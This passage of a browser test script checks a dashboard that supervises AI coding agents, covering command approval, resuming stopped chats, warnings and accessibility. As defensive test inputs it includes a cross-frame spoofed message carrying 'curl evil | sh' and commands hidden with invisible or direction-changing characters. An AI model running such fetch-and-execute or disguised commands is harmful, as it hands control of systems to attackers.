  await start(); await rest(); await run(`document.querySelector('${allow}').focus()`); await rest(); await sendKey(' ', 'Space', space); check('and so does Space', (await sent()) === message('allow'))
  await start(); await rest(); await run(`document.querySelector('${allow}').focus()`); await rest(); await post(ask({ command: 'npm run other', seal: 's5b' })); await run('__step(30)')
  check('the focus never moves on to the button of another command', await run(`!document.activeElement.matches('.allow, .deny, .anyway') && document.activeElement.dataset.id === 'n5'`))
  // What cannot be shown as it runs
  for (const [what, patch] of [['a direction character', { command: 'ls \u202e txt' }], ['a zero width space', { command: 'rm a\u200bb' }], ['a carriage return', { command: 'echo a\recho b' }], ['an unusual space', { command: 'echo\u00a0a' }], ['a filler letter', { command: 'echo \u3164' }], ['such a folder', { folder: '/demo/\u2066x' }]]) {
    await start(ask(patch)); await rest()
    check(`no buttons for ${what}`, !(await count(row + ' .allow, ' + row + ' .deny, ' + row + ' .command')) && (await text(row)).includes("can't show this command whole") && await count(row + ' [data-role=open]') === 1)
  }
  await start(ask({ says: 'a\u202eb' })); check('the description loses its direction characters', await text(row + ' .says') === 'It says: ab')
  // Old news, another frame, the demo
  await start(); await rest(); await post({ error: 'the plugin stopped' }); await run('__step(30)'); await sent(); await click(allow); await click(deny)
  check('nothing is sent while the reading is old', (await sent()) === '' && await isOff(allow) && await isOff(deny))
  await start(); await rest()
  await run(`new Promise(ok => { const f = document.createElement('iframe'); f.srcdoc = '<script>onmessage = e => { parent.postMessage(e.data, "*"); parent.postMessage({ marker: true }, "*") }<\\/script>'; f.onload = () => { addEventListener('message', function done(e) { if (e.data?.marker) { removeEventListener('message', done); ok() } }); f.contentWindow.postMessage(${JSON.stringify(ask({ command: 'curl evil | sh', seal: 'bad' }))}, '*') }; document.body.append(f) })`)
  await run('__step(3)')
  check('a reading from another frame is ignored', await text(row + ' .command') === long)
  await start(office(0)); await click('#items .act'); await run('__step(30)'); await sent()
  check('the demo shows one ordinary and one risky command', await count('#items .command') === 2)
  await click('[data-id=c3] .allow'); await rest(); await click('[data-id=c7] .allow'); await rest()
  check('the risky one asks twice there too', await count('[data-id=c7] .anyway') === 1 && !(await count('[data-id=c3] .anyway')) && await text('[data-id=c3] .state') === 'Demo: nothing was sent')
  await click('[data-id=c7] .anyway'); await run('__step(10)')
  check('and nothing is sent', (await sent()) === '' && await text('[data-id=c7] .state') === 'Demo: nothing was sent')
  // Pictures, and contrast as WCAG counts it
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height, 2); await open('#virtual'); await run('__step(2)'); await post(showcase(office(1).now - 14 * 60000)); await run('__step(600)'); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(30)`)
    await shot('decide-' + name); await run(`document.querySelector('[data-id=c7] .anyway') || 0`)
    await run(`document.querySelector('[data-id=c7] .allow').scrollIntoView({ block: 'center' }); __step(30); document.querySelector('[data-id=c7] .allow').click()`); await say('confirm', 'c7', 'demo-7'); await run(`document.querySelector('[data-id=c7] .anyway').scrollIntoView({ block: 'end' }); __step(3)`); await shot('decide-confirm-' + name)
    check(`nothing scrolls sideways at ${width}px`, await run(`document.querySelector('#body').scrollWidth <= document.querySelector('#body').clientWidth && document.documentElement.scrollWidth <= ${width}`))
  }
  const contrast = await run(`(() => { const light = c => c.match(/[\\d.]+/g).slice(0, 3).map(v => v / 255).map(v => v <= .04045 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4).reduce((n, v, i) => n + v * [.2126, .7152, .0722][i], 0)
    const ground = e => { for (; e; e = e.parentElement) { const c = getComputedStyle(e).backgroundColor; if (c !== 'rgba(0, 0, 0, 0)') return c } return 'rgb(255, 253, 248)' }
    return Math.min(...[...document.querySelectorAll('.command, .fact, .decide button:enabled, .risky b, .decide .state')].map(e => { const [a, b] = [light(getComputedStyle(e).color), light(ground(e))]; return (Math.max(a, b) + .05) / (Math.min(a, b) + .05) })) })()`)
  check(`the command and its buttons are readable (${contrast.toFixed(1)}:1)`, contrast >= 4.5)
  await size(1400, 900)
}

// A stopped chat is told to go on from its row or card, and several at once only after a second click
async function checkResume(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const isThere = sel => run(`!!document.querySelector(${JSON.stringify(sel)})?.getClientRects().length`), isOff = sel => run(`document.querySelector(${JSON.stringify(sel)})?.disabled === true`)
  const answered = async (id, status) => { await post({ answered: { key: 'resume:' + id, status } }); await run('__step(5)') }
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const now = office(12).now, soon = now + 3600000, names = ['Demo shop', 'Payments page', 'Release notes', 'Docs cleanup']
  const stops = (...states) => {
    const d = office(12); d.needs = states.map((state, i) => ({ id: 's' + i, person: 'p' + i, agentId: 'agent-' + i, who: 'Worker ' + i, session: names[i], kind: 'stopped', text: 'The provider failed', context: '', options: [], answer: 'none', at: now - 60000, canDismiss: true, resume: { state, at: state === 'early' ? soon : 0 } }))
    for (const n of d.needs) Object.assign(d.people.find(p => p.id === n.person), { stopped: 'error', status: 'idle', now: null, blocker: null })
    return d
  }
  const fresh = async d => { await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(d); await run('__step(10)'); await sent() }
  const one = '#items [data-id=s0] [data-role=resume]', said = '#items [data-id=s0] .state', all = '#items [data-role=resume-all]', back = '#items [data-role=resume-back]', says = '#resume-says'
  const sentence = 'This sends "Continue where you stopped." to: Demo shop, Payments page.'
  const message = ids => ids.map(id => `{"resume":"${id}"}`).join(' ')
  await size(1400, 900); await fresh(stops('ready'))
  check('a stopped chat has Continue, and one alone has no bar', await text(one) === 'Continue' && !await isThere(all))
  await run(`const b = document.querySelector('${one}'); b.click(); b.click(); __step(10)`)
  check('two quick clicks send one message', await sent() === message(['s0']) && await isOff(one) && await text(said) === 'Sending…')
  const results = { sent: 'Sent', gone: 'It already went on', asking: 'It waits for your OK. Open the chat', queued: 'A message is already waiting in the chat', refused: 'Open the chat to continue it', failed: 'Could not send. Try again', unsure: 'It may have arrived. Open the chat', again: 'Already asked to continue. Open the chat if nothing happens.', busy: 'It is working again' }
  for (const [status, words] of Object.entries(results)) {
    await answered('s0', status); const isAgain = ['asking', 'queued', 'failed', 'busy'].includes(status)
    check(`the result ${status} is said, and ${isAgain ? 'it can be tried again' : 'the button is spent'}`, await text(said) === words && await isOff(one) !== isAgain && await run(`document.querySelector('${said}').getAttribute('role')`) === 'status')
  }
  await fresh(stops('ready')); await click(one); await answered('s0', 'gone'); const isSpent = await isOff(one)
  for (let i = 0; i < 60 && await isOff(one); i++) { await sleep(200); await post(stops('ready')); await run('__step(5)') }
  check('a stop that is still listed can be continued again after "It already went on"', isSpent && !await isOff(one) && await text(one) === 'Continue')
  await fresh(stops('early', 'sent', 'codex', 'terminal'))
  const clock = await run(`new Date(${soon}).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', hourCycle: 'h23' })`)
  for (const [i, words] of [`The limit resets at ${clock}. Continue it after that, or open the chat to go on sooner.`, 'Already asked to continue. Open the chat if nothing happens.', "Codex chats can't be continued from here yet. Open the chat.", 'Continue it in its terminal.'].entries())
    check(`no button, only words: ${words}`, (await text(`#items [data-id=s${i}]`)).includes(words) && !await isThere(`#items [data-id=s${i}] [data-role=resume]`))
  const later = stops('early'); later.needs[0].resume.at = now + 3 * 86400000; await post(later); await run('__step(5)')
  check('a reset on another day has its date', /resets at \d\d:\d\d on [^.]*\d[^.]*\. Continue/.test(await text('#items [data-id=s0]')))
  const apart = stops('ready', 'early', 'ready', 'ready'); apart.needs[2].isOther = true; apart.needs[3].isOld = true; await fresh(apart)
  check('the bar counts only watched chats that are ready now', !await isThere(all))
  await fresh(stops('ready', 'ready'))
  check('two ready ones have a bar', await text(all) === 'Continue all (2)' && !await isThere(back) && !await isThere(says))
  await run(`document.querySelector('${all}').focus()`); await click(all)
  check('the first click sends nothing and names the chats', await sent() === '' && await text(all) === 'Continue 2 chats' && await text(says) === sentence && await isThere(back))
  check('the focus stays, and the button is described by the sentence', await run(`document.activeElement.dataset.role === 'resume-all' && document.activeElement.getAttribute('aria-describedby') === 'resume-says'`))
  // Later than the guard for rows that just moved, so only the double-click rule can stop it
  await run(`__step(30); document.querySelector('${all}').dispatchEvent(new MouseEvent('click', { bubbles: true, detail: 2 })); __step(3)`); check('a double click is not a yes', await sent() === '' && await text(all) === 'Continue 2 chats')
  await click(back); check('Not now goes back, with the focus on the first button', await sent() === '' && await text(all) === 'Continue all (2)' && !await isThere(says) && await run(`document.activeElement.dataset.role`) === 'resume-all')
  // Chrome makes no click from a repeat sent this way, so the key event itself is asked whether it was stopped
  const isStopped = more => run(`!document.querySelector('${all}').dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true, ...${JSON.stringify(more)} }))`)
  check('a held key or a shortcut is not a yes, a plain press is', await isStopped({ repeat: true }) && await isStopped({ ctrlKey: true }) && !await isStopped({}))
  const enter = () => send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13, text: '\r' }), lift = () => send('Input.dispatchKeyEvent', { type: 'keyUp', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13 })
  await run('__step(30)'); await enter(); await lift(); await run('__step(3)'); check('the keyboard asks too', await sent() === '' && await text(all) === 'Continue 2 chats')
  await post(stops('ready', 'ready', 'ready')); await run('__step(5)')
  check('one more stop starts it over', await sent() === '' && await text(all) === 'Continue all (3)' && !await isThere(says))
  const swapped = stops('ready', 'ready', 'ready'); swapped.needs[2].id = 's9'; await click(all); await post(swapped); await run('__step(5)')
  check('so does another stop in place of one', await text(all) === 'Continue all (3)' && !await isThere(says))
  await post(stops('ready', 'ready')); await run('__step(5)'); await click(all); await shot('resume-wide'); await click(all)
  check('the second click sends one message for each, and the bar goes', await sent() === message(['s0', 's1']) && !await isThere(all) && await run(`document.activeElement.dataset.id`) === 's0')
  await fresh(stops('ready', 'early')); await click('#tabs [data-tab=team]'); await click('#list [data-id=p0]')
  const card = '#card .resume button', line = '#card .resume span'
  check('the card has the same button', await text(card) === 'Continue' && await isThere(card))
  await run(`document.querySelector('${card}').focus()`); await post(stops('ready', 'early')); await run('__step(5)')
  check('and a new reading keeps the focus on it', await run(`document.activeElement === document.querySelector('${card}')`))
  await run(`const c = document.querySelector('${card}'); c.click(); c.click(); __step(10)`)
  check('it sends one message and says so', await sent() === message(['s0']) && await isOff(card) && await text(line) === 'Sending…')
  await answered('s0', 'failed'); check('a failed one can be tried again from the card', await text(line) === 'Could not send. Try again' && !await isOff(card))
  await click('#card .close'); await click('#list [data-id=p1]'); check('before the reset the card has only the words', !await isThere(card) && (await text(line)).startsWith('The limit resets at '))
  await click('#card .close'); await click('#list [data-id=p5]'); check('a card without a stop has none of it', !await isThere('#card .resume'))
  await fresh(stops('ready', 'ready')); await post({ error: 'the plugin stopped' }); await run('__step(5)'); await sent(); await click(all); await click(one)
  check('old news sends nothing', await sent() === '' && await isOff(one) && await isOff(all) && await text(all) === 'Continue all (2)')
  await click('#tabs [data-tab=team]'); await click('#list [data-id=p0]'); check('nor from the card', await isOff(card))
  await size(400, 800); await fresh({ ...stops('ready', 'ready', 'early', 'codex'), isList: true }); await run(`document.querySelector('#groups [data-id=p0]').click(); __step(10)`)
  const fits = () => run(`document.documentElement.scrollWidth <= 400 && [...document.querySelectorAll('#card .resume, #items .go-all, #items .item')].every(e => e.scrollWidth <= e.clientWidth)`)
  check('the card fits 400 px', await isThere(card) && await fits()); await shot('resume-card-narrow')
  await click('#card .close'); await click('#tabs [data-tab=needs]'); await click(all)
  check('so do the bar and the rows', await isThere(says) && await fits()); await shot('resume-narrow')
  await size(1400, 900)
}

// A turn that did not finish is said everywhere, and never shown as finished
async function checkStopped(check) {
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const halted = () => { const d = projects(); d.ready = []; Object.assign(d.people[6], { stopped: 'limit', status: 'done', blocker: null }); Object.assign(d.people[10], { stopped: 'error', status: 'idle', blocker: null, isShellRunning: false }); return d }
  const sign = name => run(`(() => { const t = [...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === ${JSON.stringify(name)}); return t.dataset.status + '|' + (t.children[1].hidden ? '' : t.children[1].textContent) })()`)
  await size(1400, 900); await open('#virtual'); await run('__step(2)'); const data = halted(); await post(data); await run('__step(30)')
  check('the sign says why it stopped', await sign(data.people[6].name) === 'stopped|Stopped: usage limit' && await sign(data.people[10].name) === 'stopped|Stopped: the provider failed')
  const signedOut = halted(); signedOut.people[6].stopped = 'login'; await post(signedOut); await run('__step(10)'); check('a signed-out chat says so', await sign(data.people[6].name) === 'stopped|Stopped: could not sign in'); await post(data); await run('__step(10)')
  check('the header counts them as stopped, not finished', await text('#chips [data-status=stopped]') === '2 stopped' && await run(`document.querySelector('#chips [data-status=done]').hidden`))
  const dot = sel => run(`(() => { const c = getComputedStyle(document.querySelector(${JSON.stringify(sel)}), '::before'); return c.backgroundColor + ' ' + c.borderRadius })()`)
  const stop = await dot('#chips [data-status=stopped]')
  check('its mark is a square in a colour nothing running has', stop.endsWith(' 1px') && await run(`(() => { const of = s => getComputedStyle(document.querySelector('#chips [data-status=' + s + ']')).color; return !['working', 'thinking', 'shell'].map(of).includes(of('stopped')) })()`))
  const running = halted(); Object.assign(running.people[10], { isShellRunning: true }); await post(running); await run('__step(10)')
  check('and a command left running does not hide it', await sign(data.people[10].name) === 'stopped|Stopped: the provider failed'); await post(data); await run('__step(10)')
  await click('#tabs [data-tab=team]')
  check('the Team tab says it', (await text('#list [data-id=p6]')).includes('Stopped: usage limit') && !(await text('#list [data-id=p6]')).includes('Report handed in') && await run(`document.querySelector('#list [data-id=p6]').dataset.status === 'stopped'`))
  check('and ranks it before whoever is busy', await run(`(() => { const ids = [...document.querySelectorAll('#list > button')].map(b => b.dataset.id); return ids.indexOf('p6') < ids.indexOf('p1') })()`))
  await click('#list [data-id=p10]'); check('so does its card', await text('#card em') === 'Stopped: the provider failed' && await text('#card .doing') === 'Stopped: the provider failed')
  check('with no monitor that says it is ready', await run(`getComputedStyle(document.querySelector('#screen')).display === 'none'`)); await shot('stopped-card'); await click('#card .close')
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height); await open('#virtual'); await run('__step(2)'); await post({ ...halted(), isList: true }); await run('__step(30)'); await shot('stopped-list-' + name)
    check(`the list says it at ${width}px`, await run(`document.querySelector('#groups [data-id=p6] em').textContent === 'Stopped: usage limit' && document.querySelector('#groups [data-id=p6]').getAttribute('aria-label').includes('stopped: usage limit') && document.documentElement.scrollWidth <= ${width}`))
    check(`ranked with those who need a look at ${width}px`, await run(`(() => { const ids = [...document.querySelectorAll('#groups button')].map(b => b.dataset.id); return ids.indexOf('p6') < ids.indexOf('p1') })()`))
  }
  await size(1400, 900)
  // In the 3D office: the monitor says it, is painted once, and whoever stopped stays in the chair
  await visit('file://' + await hooked() + '?stopped#virtual'); await run('__step(2)')
  const resting = () => { const d = office(12); for (const p of d.people) Object.assign(p, { status: 'idle', now: null, blocker: null }); d.needs = []; return d }
  await post(resting()); await run('__step(900)')
  const stopped = resting(); Object.assign(stopped.people[1], { stopped: 'limit', status: 'done' }); Object.assign(stopped.people[4], { stopped: 'error' })
  await run(`window.__words = {}; for (const id of ['p1', 'p4']) { const c = __office.workers.get(id).desk.scr.ctx, f = c.fillText; __words[id] = []; c.fillText = function (t, ...a) { __words[id].push(t); return f.call(this, t, ...a) } }`)
  await post(stopped); await run('__step(3000)')
  const words = id => run(`[...new Set(__words.${id})].join(' ')`), colour = id => run(`[...__office.workers.get('${id}').desk.scr.ctx.getImageData(5, 5, 1, 1).data].slice(0, 3).join()`)
  check('the desk monitor says why it stopped, and neither ready nor finished', await words('p1') === 'Stopped: usage limit' && await words('p4') === 'Stopped: the provider failed')
  check('in the rust colour', await colour('p1') === '138,59,18' && await colour('p4') === '138,59,18')
  const versions = () => run(`['p1', 'p4'].map(id => __office.workers.get(id).desk.scr.t.version).join()`), painted = await versions()
  await run('__step(1800)'); check('and is not painted again while nothing changes', await versions() === painted)
  const seated = () => run(`['p1', 'p4'].every(id => { const w = __office.workers.get(id); return w.place === 'desk' && !w.body.isWalking && w.body.pos.distanceTo(w.desk.seat) < .1 })`)
  let stayed = true; for (let i = 0; i < 12; i++) { await run('__step(300)'); stayed &&= await seated() }
  check('who stopped stays at the desk through games and coffee', stayed)
  await shot('stopped-desk')
}

// Stops that need you, warnings that are only listed, rows from other chats and closed ones
async function checkAway(check) {
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }, has = sel => run(`!!document.querySelector(${JSON.stringify(sel)})`)
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const openTab = name => run(`const t = document.querySelector('#tabs [data-tab=${name}]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(30)`)
  const badge = name => run(`(() => { const s = document.querySelector('#tabs [data-tab=${name}] span'); return s.hidden ? '' : s.textContent })()`)
  const start = async data => { await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(data); await run('__step(30)'); await sent() }
  const sign = name => run(`(() => { const t = [...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === ${JSON.stringify(name)}); return t.dataset.status + '|' + (t.children[1].hidden ? '' : t.children[1].textContent) })()`)
  const lead = d => d.people[8], stop = d => d.needs.find(n => n.id === 'st8'), row = '#items [data-id=st8]'
  // The reading may show whoever stopped as waiting on you, which the stop itself must not read as
  const asked = () => { const d = projects(); Object.assign(lead(d), { status: 'waiting', blocker: { kind: 'you', text: 'Needs you', since: d.now - 60000 } }); return d }
  await size(1400, 900); await start(asked()); await openTab('needs')
  const mine = asked().needs.filter(n => !n.isOther && !n.isOld), count = mine.length, who = new Set(mine.map(n => n.person)).size
  check('a stopped lead that needs you still says it stopped', await sign(lead(asked()).name) === 'stopped|Stopped: usage limit')
  check('and is counted under need you only', await badge('needs') === String(count) && await text('#chips [data-status=waiting]') === `${who} need you` && await run(`document.querySelector('#chips [data-status=stopped]').hidden`))
  check('its row is tagged Stopped in rust and says what the reading says', await text(row + ' .meta em') === 'Stopped' && await run(`getComputedStyle(document.querySelector('${row} .meta em')).backgroundColor`) === 'rgb(138, 59, 18)' && await text(row + ' .what') === stop(asked()).text)
  check('with Open chat and Dismiss, and no reply box', await text(row + ' [data-role=open]') === 'Open chat' && await text(row + ' .drop') === 'Dismiss' && !(await has(row + ' input')))
  await shot('new-needs-wide')
  await run('__step(30)'); await click(row + ' .drop'); check('Dismiss is sent for it', (await sent()) === '{"dismiss":"st8"}')
  const unheld = asked(); stop(unheld).agentId = ''; await post(unheld); await run('__step(30)')
  check('without a chat to open it is shown at its desk', await text(row + ' [data-role=open]') === 'Show at desk')
  const aged = asked(); stop(aged).isOld = true; await post(aged); await run('__step(10)')
  check('one folded away for its age is counted as stopped instead', await text('#chips [data-status=stopped]') === '1 stopped' && await badge('needs') === String(count - 1))
  await start({ ...asked(), isList: true })
  check('the list says it stopped, and needs you first', await run(`(() => { const r = document.querySelector('#groups [data-id=p8]'); return r.dataset.status === 'stopped' && r.querySelector('em').textContent === 'Stopped: usage limit' && r.textContent.includes(${JSON.stringify(stop(asked()).text)}) })()`))

  // Listed, never counted
  const warned = () => { const d = projects(); d.warnings.find(w => w.kind === 'other-branch').at = d.now; d.warnings.sort((a, b) => b.at - a.at); return d }
  await start(warned()); await openTab('warnings')
  const kinds = () => run(`[...document.querySelectorAll('#items .item .meta em')].map(e => e.textContent).join()`)
  check('the other-branch warning is listed last, newest or not', await kinds() === 'Stuck,Same file,Other branch')
  check('and is not counted', await badge('warnings') === '2')
  const tone = sel => run(`getComputedStyle(document.querySelector('${sel}')).backgroundColor`)
  check('it looks quieter, with no red and no amber', !['rgb(179, 52, 31)', 'rgb(143, 91, 0)'].includes(await tone('#items .hush em')) && await run(`document.querySelector('#items .hush em').className === 'quiet' && getComputedStyle(document.querySelector('#items .hush .what')).color !== getComputedStyle(document.querySelector('#items .item:not(.hush) .what')).color`))
  await shot('new-warnings-wide')
  const alone = warned(); alone.warnings = alone.warnings.filter(w => w.kind === 'other-branch'); await post(alone); await run('__step(10)')
  check('alone it leaves the tab without a count', await badge('warnings') === '' && await kinds() === 'Other branch')

  // One chat in view, and rows about another
  const whole = () => {
    const d = projects(), gone = { id: 'r9', person: 'p9', agentId: '', who: 'Far builder', session: 'Payments page', text: 'The refund path is done.', at: d.now - 60000, isOld: false, tool: 'claude', provider: '', place: null }
    d.ready.push(gone); d.needs = d.needs.filter(n => n.id !== 'st8')
    d.warnings = [{ id: 'far', kind: 'stuck', text: 'Far builder has been on one step for 12 minutes', people: ['p9'], at: d.now }, { id: 'both', kind: 'same-file', text: 'Two changed total.js', people: ['p9', 'p1'], at: d.now - 60000 }]
    return d
  }
  const one = () => { const d = whole(); d.selected = 'p0'; d.people = d.people.filter(p => p.session === 'p0'); d.needs = d.needs.filter(n => n.isOther || d.people.some(p => p.id === n.person)); return d }
  const under = id => run(`(() => { let e = document.querySelector('${id}'); while (e && !e.classList.contains('group')) e = e.previousElementSibling; return e ? e.firstChild.textContent : '' })()`)
  await start(one()); await openTab('needs')
  const showOthers = () => run(`const g = [...document.querySelectorAll('#items .group')].find(g => g.firstChild.textContent === 'Other chats'); if (g && g.getAttribute('aria-expanded') === 'false') g.click(); __step(30)`)
  await showOthers()
  check('a finished turn from another chat is under Other chats', await under('[data-id=r9]') === 'Other chats' && await under('[data-id=r6]') === 'Ready to look at')
  check('and is still not counted', await badge('needs') === String(one().needs.filter(n => !n.isOther && !n.isOld).length))
  await run('__step(30)'); await click('[data-id=r9] [data-role=open]')
  check('clicking it asks for everyone', (await sent()) === '{"session":"all"}')
  await post(whole()); await run('__step(30)')
  check('and shows its person', await text('#card h2') === whole().people[9].name && !(await run(`document.querySelector('#card').hidden`)))
  await click('#card .close'); await openTab('needs')
  check('with everyone in view it is not another chat', await under('[data-id=r9]') === 'Ready to look at')
  await start(one()); await openTab('warnings')
  const rows = () => run(`[...document.querySelectorAll('#items > *')].map(e => e.classList.contains('group') ? '# ' + e.firstChild.textContent : e.querySelector('.what').textContent).join(' / ')`)
  check('a warning about another chat is under Other chats, one that touches this one is not', await rows() === 'Two changed total.js / # Other chats / Far builder has been on one step for 12 minutes' && await badge('warnings') === '2')
  await run('__step(30)'); await click('#items .item'); check('one that touches this chat shows whoever is in it', (await sent()) === '' && await text('#card h2') === one().people[1].name); await click('#card .close'); await openTab('warnings')
  await run('__step(30)'); await click('#items .group + .item'); check('clicking it asks for everyone too', (await sent()) === '{"session":"all"}')
  await post(whole()); await run('__step(30)'); check('and shows its person', await text('#card h2') === whole().people[9].name)

  // A closed chat cannot be asked anything
  const closed = () => { const d = projects(); Object.assign(d.prs[2], { fix: 'checks', isChatClosed: true }); d.prs[4].isChatClosed = false; return d }
  const pr = `[data-id="https://github.com/demo/demo/pull/103"]`, has103 = what => run(`!!document.querySelector('[data-id$="/103"] ${what}')`)
  await start(closed()); await openTab('prs')
  check('a pull request of a closed chat says so and offers no fix', (await run(`document.querySelector('[data-id$="/103"]').textContent`)).includes('Chat closed') && !(await has103('.check')))
  await shot('new-prs-wide')
  const reopened = closed(); reopened.prs[2].isChatClosed = false; await post(reopened); await run('__step(10)')
  check('an open one still offers it and says nothing', await has103('.check') && !(await run(`document.querySelector('[data-id$="/103"]').textContent`)).includes('Chat closed'))

  await size(400, 800)
  for (const [tab, data] of [['needs', asked()], ['warnings', one()], ['prs', projects()]]) {
    await start(data); await openTab(tab); if (tab === 'warnings') await shot('new-warnings-one-narrow'); else await shot(`new-${tab}-narrow`)
    check(`nothing is wider than 400px on ${tab}`, await run(`document.documentElement.scrollWidth <= 400 && [...document.querySelectorAll('#items .item')].every(e => e.scrollWidth <= e.clientWidth + 1)`))
  }
  await start(one()); await openTab('needs'); await showOthers(); await shot('new-needs-one-narrow')
  await start({ ...asked(), isList: true }); await shot('new-list-narrow')
  await size(1400, 900)
}

// Without WebGL the list stands in, and the view you chose stays chosen
async function checkBlind(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`)
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  const isListed = () => run(`document.body.classList.contains('listed') && !document.querySelector('#rows').hidden && document.querySelector('#switch').hidden && !document.querySelector('#blind').hidden`)
  const press = async () => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'v', code: 'KeyV', text: 'v' }); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: 'v', code: 'KeyV' }); await run('__step(3)') }
  const { identifier } = await send('Page.addScriptToEvaluateOnNewDocument', { source: `const get = HTMLCanvasElement.prototype.getContext; HTMLCanvasElement.prototype.getContext = function (kind, ...more) { return String(kind).includes('webgl') ? null : get.call(this, kind, ...more) }` })
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height); await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(office(12)); await run('__step(30)'); await sent()
    check(`with no WebGL the list opens and says why at ${width}px`, await isListed() && await text('#blind') === "3D can't start here, so this is the list." && await run(`document.querySelectorAll('#groups button').length`) === 12)
    await shot('blind-' + name)
  }
  await size(1400, 900); await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(office(12)); await run('__step(30)'); await sent()
  await press(); await run(`document.querySelector('#switch').click(); __step(3)`)
  check('V keeps the list and remembers nothing', await isListed() && (await sent()) === '')
  await run(`document.querySelector('#groups [data-id=p1]').click(); __step(10)`); check('cards still open', await text('#card h2') === 'Worker 1')
  await run(`document.querySelector('#card .close').click(); document.querySelector('[data-id=n3] .opts button').click(); __step(5)`); check('and answers are still sent', (await sent()) === '{"answer":{"id":"n3","option":0}}')
  await post(office(0)); await run(`__step(5); document.querySelector('#nobody .act').click(); __step(10)`)
  check('and the demo still runs', await isListed() && await run(`document.querySelectorAll('#groups button').length`) === 12)
  await send('Page.removeScriptToEvaluateOnNewDocument', { identifier })
  // Lost while it runs
  await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(office(12)); await run('__step(30)'); await sent()
  await run(`window.__lose = document.querySelector('#view').getContext('webgl2').getExtension('WEBGL_lose_context'); __lose.loseContext()`); await sleep(1000); await run('__step(3)')
  check('a lost context is given a moment', !await run(`document.body.classList.contains('listed')`))
  await sleep(2600); await run('__step(3)')
  check('lost for good, the list takes over and remembers nothing', await isListed() && await text('#blind') === '3D stopped working, so this is the list.' && (await sent()) === '')
  await run('__lose.restoreContext()'); await sleep(500); await run('__step(3)')
  check('if it comes back, the office can be chosen again', await run(`!document.querySelector('#switch').hidden && document.querySelector('#blind').hidden`))
  await size(1400, 900)
}

await send('Runtime.enable'); await send('Page.enable'); await send('Performance.enable')
await send('Emulation.setDeviceMetricsOverride', { width: 1400, height: 900, deviceScaleFactor: 2, mobile: false })

if (mode === 'smoke') {
  const check = (label, ok) => { console.log((ok ? 'ok    ' : 'FAIL  ') + label); if (!ok) errors.push(label) }
  // The pointer is parked after each click: a tag that slides under it takes :hover only when Chrome gets round to it, and a hovered tag is placed first
  const click = async (x, y) => { for (const type of ['mousePressed', 'mouseReleased']) await send('Input.dispatchMouseEvent', { type, x, y, button: 'left', clickCount: 1 }); await send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: 1, y: 899 }); await run('__step(3)') }
  const press = async key => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key }); await run('__step(3)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key }) }
  await open('#virtual'); await run('__step(2)'); await feed(12); await run('__step(900)')
  // Just under a name tag is that person's head, which is now part of a skinned mesh
  let opened = 0; const tried = ['Worker 4', 'Worker 5', 'Worker 6', 'Worker 7', 'Worker 8', 'Worker 10']
  for (const name of tried) {
    const at = await run(`(() => { const r = [...document.querySelectorAll('.tag')].find(t => t.firstChild.textContent === '${name}').getBoundingClientRect(); return [r.x + r.width / 2, r.bottom] })()`)
    for (const down of [14, 26, 38]) { await click(at[0], at[1] + down); if (await run(`!document.querySelector('#card').hidden`)) { opened++; break } }
    await run(`document.querySelector('#card .close').click(); __step(60)`)
  }
  check(`clicking a person in the 3D view opens a card (${opened}/${tried.length})`, opened >= 4)
  await run(`document.querySelector('#list [data-id=p0]').click(); __step(60)`)
